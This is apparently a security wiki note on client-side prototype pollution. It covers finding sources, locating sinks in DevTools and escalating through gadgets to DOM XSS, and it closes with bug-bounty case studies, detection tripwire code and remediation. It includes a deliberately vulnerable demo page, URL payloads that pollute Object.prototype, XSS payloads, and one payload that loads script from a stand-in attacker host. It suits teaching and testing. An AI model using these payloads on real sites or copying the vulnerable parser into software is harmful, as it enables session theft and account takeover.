# Client-Side Prototype Pollution

Client-side prototype pollution (CSPP) is the browser-resident form of the bug, where attacker-controlled URL or message data is parsed into an object graph in a way that writes properties onto `Object.prototype`, after which a gadget elsewhere on the page converts that inherited data into DOM XSS.

> [!warning] Authorized use only
> The payloads below execute JavaScript in a victim's browser session. Test only against applications you own or are explicitly authorized in writing to assess. Delivering a CSPP link to a third party is an attack, not research.

Read [[Prototype-Pollution]] first for the prototype-chain mechanics and the three dangerous keys — this note assumes them and focuses on the browser workflow.

---

## Overview

Client-side exploitation is a three-stage hunt, and it pays to keep the stages separate because each has a different failure mode:

1. **Source** — find an input that lands in a recursive write. On the client this is almost always the URL.
2. **Sink** — identify the code performing the write, so you know what key syntax it accepts.
3. **Gadget** — find a property that some other script reads and passes into an HTML or script sink.

Stage 1 tells you the bug exists. Only stage 3 gives you impact. Plenty of real applications are pollutable but have no reachable gadget — that is a valid, lower-severity finding, not a failed test.

The compensating advantage over the server-side variant is total observability: you have the console, breakpoints, and the whole call stack. And because pollution dies at page reload, you can iterate as fast as you can retype a URL.

---

## Stage 1 — Finding the source

The dominant client-side source is a **URL parsed into a nested object**. Single-page applications routinely turn `?a[b]=c` or `#a[b]=c` into `{a: {b: 'c'}}` for routing, analytics, or state restoration. Any parser that creates intermediate objects from bracket or dot notation is a candidate.

Here is a complete, self-contained vulnerable page. Save it and open it with the query strings below.

```html
<!-- vulnerable-cspp.html -->
<meta charset="utf-8">
<title>CSPP demo</title>
<h1>Search</h1>
<div id="out"></div>

<script>
// SOURCE + SINK: turns ?a[b]=c into a nested object, descending through any key.
function parseParams(queryString) {
  const params = {};
  for (const pair of queryString.replace(/^[?#]/, '').split('&')) {
    if (!pair) continue;
    const [rawKey, rawVal] = pair.split('=');
    const key = decodeURIComponent(rawKey);
    const val = decodeURIComponent(rawVal || '');
    const nested = key.match(/^([^\[]+)\[([^\]]+)\]$/);
    if (nested) {
      if (!params[nested[1]]) params[nested[1]] = {};  // reads through __proto__
      params[nested[1]][nested[2]] = val;              // writes to Object.prototype
    } else {
      params[key] = val;
    }
  }
  return params;
}

const config = parseParams(location.search);

// GADGET: an unrelated feature reads a property that may be inherited.
const opts = { message: 'Ready' };
document.getElementById('out').innerHTML =
  (opts.transport_url ? '<script src="' + opts.transport_url + '"><\/script>' : '') +
  opts.message;
</script>
```

Confirm pollution, then fire the gadget:

```text
vulnerable-cspp.html?__proto__[ppTest]=polluted
vulnerable-cspp.html?__proto__[transport_url]=data:,alert(document.domain)//
```

The equivalent logic verified on Node v24.18.0 — the same parser, proving both key spellings reach the prototype:

```javascript
parseParams('?__proto__[isAdmin]=true');
({}).isAdmin;                                    // true

// deeper parser accepting constructor[prototype][x]
parseDeep('?constructor[prototype][gadget]=injected');
({}).gadget;                                     // "injected"
```

### Where else client-side sources hide

| Source | Why it reaches a merge | Note |
| --- | --- | --- |
| `location.search` / `location.hash` | Parsed into a config or router state object | The hash is never sent to the server, so it bypasses server-side WAFs entirely |
| `JSON.parse` of `localStorage` / `sessionStorage` | Restored state merged into defaults | Requires a prior write primitive, but persists across reloads |
| `postMessage` data | Merged into component state by the receiver | See [[postMessage-Vulnerabilities]] |
| `document.cookie` | Parsed into an options object | Often overlooked in review |
| `window.name` | Read as a cross-navigation channel | Attacker-controlled from the referring page |

Both key spellings must always be tested, since denylists that block only `__proto__` are the most common partial fix:

```text
?__proto__[ppTest]=polluted
?__proto__.ppTest=polluted
?constructor[prototype][ppTest]=polluted
?constructor.prototype.ppTest=polluted
```

---

## Stage 2 — Confirming pollution in DevTools

Work in the console; it is far faster than any tooling.

```javascript
// 1. Baseline BEFORE navigating — is the property already defined?
({}).ppTest;                                              // undefined

// 2. Navigate to the candidate URL, then re-check
({}).ppTest;                                              // "polluted"

// 3. Prove it is inherited, not an own property of some object you are holding
Object.prototype.ppTest;                                  // "polluted"
Object.getOwnPropertyDescriptor(Object.prototype, 'ppTest');
// { value: 'polluted', writable: true, enumerable: true, configurable: true }
```

An `enumerable: true` descriptor means the write came from plain assignment — the recursive-merge signature. A property that is present but *non*-enumerable usually indicates a gadget routed through `Object.defineProperty` instead.

### Locating the exact sink

Knowing *which* line writes the property tells you what key syntax the parser accepts, which is often the difference between a blocked and a working payload. Set a breakpoint on the write itself:

```javascript
// Run this BEFORE triggering the vulnerable code path, then reload.
// The debugger pauses inside the merge, and the call stack names the sink.
Object.defineProperty(Object.prototype, 'ppTest', {
  configurable: true,
  set(value) { debugger; console.trace('polluted with', value); }
});
```

Alternatives when a breakpoint is awkward:

- **Sources panel → search (`Ctrl+Shift+F`)** across all loaded scripts for `merge`, `extend`, `deepClone`, `defaultsDeep`, `__proto__`, `setWith`.
- **"Pause on exceptions"** plus a deliberately malformed payload, to surface the parser in the stack.
- Enable **source maps** — bundled and minified code is otherwise very hard to read. See [[Analyzing-JavaScript-Files]].

### DOM Invader

PortSwigger's **DOM Invader**, bundled with [[Burp-Suite]]'s embedded Chromium browser, automates both halves of the hunt. Enable *prototype pollution* in the DOM Invader settings, browse the target, and it will fuzz candidate sources, report which key syntaxes pollute, and then scan for gadgets that reach a sink. Use it for coverage, but confirm every finding by hand — you need to understand the sink to write a reliable payload.

---

## Stage 3 — Escalating to DOM XSS

The gadget is the payload's real target. You are looking for code shaped like this — an optional property read from an object that does not define it:

```javascript
if (config.someProperty) { /* ... property flows into a sink ... */ }
const value = options.thing || 'default';
element.innerHTML = template(data.userHtml);
```

Because the object has no *own* `someProperty`, the read falls through to the polluted prototype and returns your value.

### Worked example — script `src` gadget

```html
<script>
// Application code: a legitimate loader with an optional override.
const settings = { name: 'analytics' };
const s = document.createElement('script');
s.src = settings.scriptUrl || '/js/analytics.js';   // GADGET
document.head.appendChild(s);
</script>
```

```text
?__proto__[scriptUrl]=https://attacker.example/x.js
```

### Worked example — `innerHTML` gadget

```html
<script>
const widget = { title: 'Dashboard' };
document.getElementById('panel').innerHTML =
  '<h2>' + widget.title + '</h2>' + (widget.footerHtml || '');   // GADGET
</script>
```

```text
?__proto__[footerHtml]=<img src=x onerror=alert(document.domain)>
```

### Common client-side gadget shapes

| Gadget property flows into | Resulting sink | Typical payload |
| --- | --- | --- |
| `script.src` / dynamic loader URL | Script load | An attacker-hosted URL, or `data:,alert(1)` |
| `innerHTML` / template fragment | HTML parse | `<img src=x onerror=alert(1)>` |
| `iframe.srcdoc` | Nested document | `<script>alert(1)</script>` |
| `location` / redirect target | Navigation | `javascript:alert(1)` |
| `eval` / `Function` / `setTimeout` string arg | Code execution | `alert(1)` |
| Sanitiser config (allowed tags/attrs) | Weakened filtering | Re-enable `onerror`, `<script>` |
| CSP `nonce` read by a script injector | CSP bypass | A known nonce value |

`javascript:` and `data:` URLs are worth calling out because engine behaviour differs and has changed: `javascript:` in a navigation sink still executes in current Chrome, Firefox, and Safari, whereas `data:` URLs were blocked for **top-level navigation** in Chrome from version 60 and in Firefox from version 59 — but remain usable in sinks such as `script.src`. Confirm against the specific engine and version in scope rather than assuming, and cross-check the sink list in [[DOM-Based-Cross-Site-Scripting]] rather than treating any table as complete.

For the catalogue of documented library gadgets and how to hunt new ones, see [[Prototype-Pollution-Gadgets]].

---

## Real-world case studies (s1r1us et al., 2021)

A 2021 research effort by s1r1us and a team of collaborators (Sergey Bobrov/BlackFan, Mohan Sri Rama Krishna P/s1r1us, terjanq, Beomjin Lee/posix, Masato Kinugawa, Nikita Stupin, Rahul Maini, Harsh Jaiswal, Mikhail Egorov, and Melar Dev) systematically hunted CSPP across bug-bounty targets and published detailed findings, tooling, and root-cause analysis. The team reports identifying **18 vulnerable libraries**, filing roughly **80 vulnerability-disclosure-program reports**, and finding **over 1,000 unreported vulnerable sites** through automated scanning. The source cites no CVE identifiers for any of these findings — only the Jira Service Management version range noted below is given as an identifier.

### Detection tooling used by this research (does not include DOM Invader)

The source's own methodology is worth recording precisely, because it does **not** mention PortSwigger's DOM Invader anywhere — that tool is credited separately, above, to PortSwigger's own documentation, and should not be conflated with this team's approach:

- A **Selenium** bot to mass-test candidate subdomains for pollution.
- **PPScan**, a Chrome extension the team built for detection (`github.com/msrkp/PPScan`).
- A **CodeQL** query, written by GitHub Security Lab researcher `@asgerf`, that traces `RemoteFlowSource` taint from sources such as `location.hash`/`location.search` down to dangerous sinks — run across JS bundles pulled from top-paying bounty programs to find candidates for the self-XSS-to-reflected-XSS pattern described below.
- Burp Suite extensions that wrap SecurityMB's `pollute.js` match-and-replace rules (maintained at `github.com/BlackFan/cspp-tools`) to fuzz pollution automatically during normal browsing.
- filedescriptor's `untrusted-types` tool, a Trusted-Types-based DOM sink logger, used to help locate one of the jQuery gadgets below.

### Detection pattern: location-parsing to prototype pollution

The team's Case 1 targets client-side "deparam"-style parsers of `location.hash`/`location.search` — the source states that in their testing, **roughly 80% of the nested-parameter parsers they found were vulnerable to prototype pollution**, using canjs's `deparam` function as a worked example. Four payload variants are given to cover both key spellings and both intermediate-object and terminal-property writes:

```text
#x[__proto__][abaeead]=abaeead
#x.__proto__.edcbcab=edcbcab
#__proto__[eedffcb]=eedffcb
#__proto__.baaebfc=baaebfc
```

### Detection pattern: self-XSS made exploitable via CodeQL

Case 2 covers pages where client-side data processing pollutes a value that only affects the *current user's own view* (self-XSS) — normally out of scope for bounty programs — but where CodeQL taint analysis across a bounty program's shipped JS reveals the same sink is also reachable from a **cross-user** source, converting it into reflected XSS.

### Case studies

- **SwiftType Search widget.** jQuery's `$.each` iterator walks a `_userServerConfiguration.install.hooks` object and reaches `eval`. Payload: `#__proto__[xxx]=alert(1)`.
- **jQuery `.off()` gadget** (credited to BlackFan). A three-property pollution chain (`preventDefault`, `handleObj`, `delegateTarget`) reaches execution through jQuery's internal event-handling code.
- **jQuery `wrapMap` gadget** — found via filedescriptor's `untrusted-types` DOM sink logger.
- **knockout.js numeric-index gadget** (credited to SecurityMB).
- **Case study 1 — undisclosed target, $4,000 bounty.** Found via the CodeQL query. Initial impact through a Web Worker gadget was assessed by the researchers as "very low (nothing?)"; the finding was escalated to full account takeover by framing the target's SAML login flow.
- **Case study 2 — Jira Service Management (4.16.0, <4.18.0).** Root cause was Backbone's query-string parsing; `posix` found a universal gadget. Payouts: **$2,000 from Mozilla** (reported against `jira.mozilla.com`) and **$600 from Atlassian** (reported by BlackFan). Atlassian's first patch was bypassed because its `_setParamValue` function stripped `[]` and `%5B%5D` only *after* the denylist check ran, so `__pro[]to__.div=...` — with the brackets reinserted post-check — still reached the prototype.
- **Case study 3 — apple.com, $6,000** (Rahul Maini and Harsh Jaiswal). Root cause was the same canjs `deparam` pattern as the location-parsing detection case above. Apple's first patch was bypassed using `constructor[prototype]` instead of `__proto__`; Apple's eventual fix was to remove the vulnerable location-parsing feature entirely rather than patch around it.
- **Case study 4 — HubSpot Analytics**, described in the source as "used by more than 121,000 companies." Root cause was jQuery's `deparam` utility. Reported via Bugcrowd and initially declared out of scope. Two bypasses followed: a denylist that blocked only the literal string `__proto__`, then (via Nikita Stupin) `?__proto__=&0[taint]=polluted`, which supplies an empty `__proto__` key followed by a numeric-indexed nested key that still reaches the prototype through the parser's array-merge path. HubSpot's eventual fix uppercases dangerous key names before comparison.
- **Case study 5 — Segment Analytics** (Masato Kinugawa). Root cause was the `component/querystring` library, exploitable only through **numeric-key** pollution (`?__proto__[123]=qwerty`), not named-property pollution. The source states explicitly: *"We couldn't achieve XSS in any of the applications vulnerable to this issue"* — Segment's own site is cited as one such case with no working gadget found, and Trello is cited as a separate live example of the same numeric-key-only pollution pattern.

### Mitigations recommended by this source

- Apply a **denylist on `__proto__`, `prototype`, and `constructor`** immediately before the assignment that performs the merge — not earlier in the pipeline, where a later transformation (as in the Jira/HubSpot bypasses above) can reintroduce the stripped characters.
- Node.js's `--disable-proto` flag as a runtime backstop.
- A (at the time of writing) proposed WICG Document Policy feature to freeze `Object.prototype` at the platform level, rather than relying on every application to defend itself individually.

Source: s1r1us et al., ["Exploiting Client-Side Prototype Pollution in the wild"](https://blog.s1r1us.ninja/research/PP).

## Impact

| Impact | Mechanism | Severity driver |
| --- | --- | --- |
| DOM XSS | Gadget carries the polluted value into an HTML or script sink | Full script execution in the origin — session theft, account takeover |
| Client-side security-control bypass | Polluted config disables sanitiser options or supplies a CSP nonce | Re-enables otherwise-blocked payloads |
| Open redirect | Polluted navigation target | Phishing; see [[Unvalidated-Redirects-and-Forwards]] |
| UI redress / logic tampering | Polluted feature flags or defaults alter rendering | Varies with application |
| Anti-CSRF weakening | Polluted request options strip or alter headers | Chains into [[Cross-site-Request-Forgery-(CSRF-XSRF)]] |

Severity hinges on whether a gadget exists. Pollution with no reachable gadget is a genuine but low-severity finding — report it as a weakness and say plainly that no exploitation path was identified.

> [!note] Scope of the damage
> Client-side pollution affects only the victim's tab and disappears on reload. It is a *per-victim* attack requiring the target to visit a crafted URL — closer in delivery model to reflected XSS than to a server-side compromise.

---

## Detection

**For testers:**

- Append `?__proto__[ppTest]=polluted` and `?constructor[prototype][ppTest]=polluted` to every page that takes parameters, then read `({}).ppTest` in the console.
- Repeat with the fragment (`#__proto__[ppTest]=polluted`). Fragments never reach the server, so server-side filtering cannot help — and server-side logs will not record the attempt.
- Run DOM Invader across the application for breadth.

**For defenders — instrumentation.** Detecting CSPP in production means watching for unexpected writes to `Object.prototype`. Install a canary early in page load, before application scripts run:

```javascript
// Report-only tripwire. Load as the first script in <head>.
['isAdmin', 'src', 'innerHTML', 'transport_url', 'template', 'nonce'].forEach((prop) => {
  Object.defineProperty(Object.prototype, prop, {
    configurable: true,
    set(value) {
      navigator.sendBeacon('/csp-report/proto', JSON.stringify({
        property: prop,
        value: String(value).slice(0, 200),
        url: location.href,
        stack: new Error().stack
      }));
      Object.defineProperty(this, prop, {
        value, writable: true, enumerable: true, configurable: true
      });
    }
  });
});
```

The inner `defineProperty` preserves normal semantics for legitimate own-property assignment, so the tripwire reports without breaking the application. Choose canary names that match your actual gadget surface.

**Supporting signals:**

- A [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] in report-only mode surfaces the *consequence* — unexpected script loads or inline execution — even when the pollution itself is invisible.
- Log requests whose query string or fragment contains `__proto__`, `constructor`, or `prototype`. Fragments require client-side reporting to observe at all.

---

## Remediation

- **Do not parse URL parameters into nested objects** unless the feature genuinely requires it. Flat `URLSearchParams` has no recursive descent and therefore no pollution path:

  ```javascript
  const params = new URLSearchParams(location.search);
  const page = params.get('page');   // a string, never an object graph
  ```

- **Block the dangerous keys in any recursive write**, covering `__proto__`, `constructor`, and `prototype`, and iterate with `Object.keys()` rather than `for...in` so already-polluted entries cannot ride along. See the `safeMerge` implementation in [[Prototype-Pollution]].
- **Use `Object.create(null)` or `Map`** for any object built from untrusted keys — this removes the prototype link rather than filtering paths into it.
- **Freeze the prototype** as a backstop: `Object.freeze(Object.prototype)` at the top of the entry bundle, verified to block both the `__proto__` and `constructor.prototype` routes. Test first, since libraries that extend prototypes will break.
- **Remove the gadget as well as the source.** Defence in depth means the pollution should be harmless even if a source is reintroduced. Replace `innerHTML` with `textContent`, validate URLs against an allowlist of schemes before assigning to `src`, and prefer `Object.hasOwn(obj, key)` over truthiness checks on optional properties.
- **Adopt [[Trusted-Types]]** to make DOM XSS sinks refuse plain strings outright — this severs the gadget-to-sink link for the entire class, not just for prototype pollution.
- **Deploy a strict [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]]** so that a gadget reaching `script.src` cannot load an attacker-hosted origin.
- **Keep dependencies current.** Prototype pollution is CWE-1321; run `npm audit` and check advisories for merge and clone utilities.

---

## References

- Gareth Heyes, PortSwigger Research — *Widespread prototype pollution gadgets*, 22 June 2022
- Olivier Arteau — *Prototype pollution attack in NodeJS application*, NorthSec 2018
- s1r1us et al. — [Exploiting Client-Side Prototype Pollution in the wild](https://blog.s1r1us.ninja/research/PP)
- PortSwigger Web Security Academy — Prototype pollution; *Finding client-side prototype pollution sources and gadgets*
- PortSwigger — DOM Invader documentation (prototype pollution mode)
- MDN Web Docs — `Object.prototype.__proto__`; `Object.defineProperty()`; `URLSearchParams`
- Chrome Platform Status / Mozilla — blocking top-level navigation to `data:` URLs (Chrome 60, Firefox 59)
- MITRE — CWE-1321

---

## Related
- [[Prototype-Pollution]] — the hub note covering prototype mechanics and the dangerous keys.
- [[Prototype-Pollution-Gadgets]] — documented gadget classes and how to hunt for new ones.
- [[Server-Side-Prototype-Pollution]] — the Node.js variant, where pollution persists across users.
- [[DOM-Based-Cross-Site-Scripting]] — the sink catalogue that gadgets terminate in.
- [[DOM-Clobbering]] — a related technique for injecting unexpected properties without script.
- [[postMessage-Vulnerabilities]] — a non-URL source that frequently feeds merges.
- [[Trusted-Types]] — removes the string-to-sink step that gadgets depend on.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — limits what a successful gadget can load or execute.
- [[Analyzing-JavaScript-Files]] — finding merge and clone utilities in shipped bundles.
- [[Burp-Suite]] — DOM Invader automates source and gadget discovery.
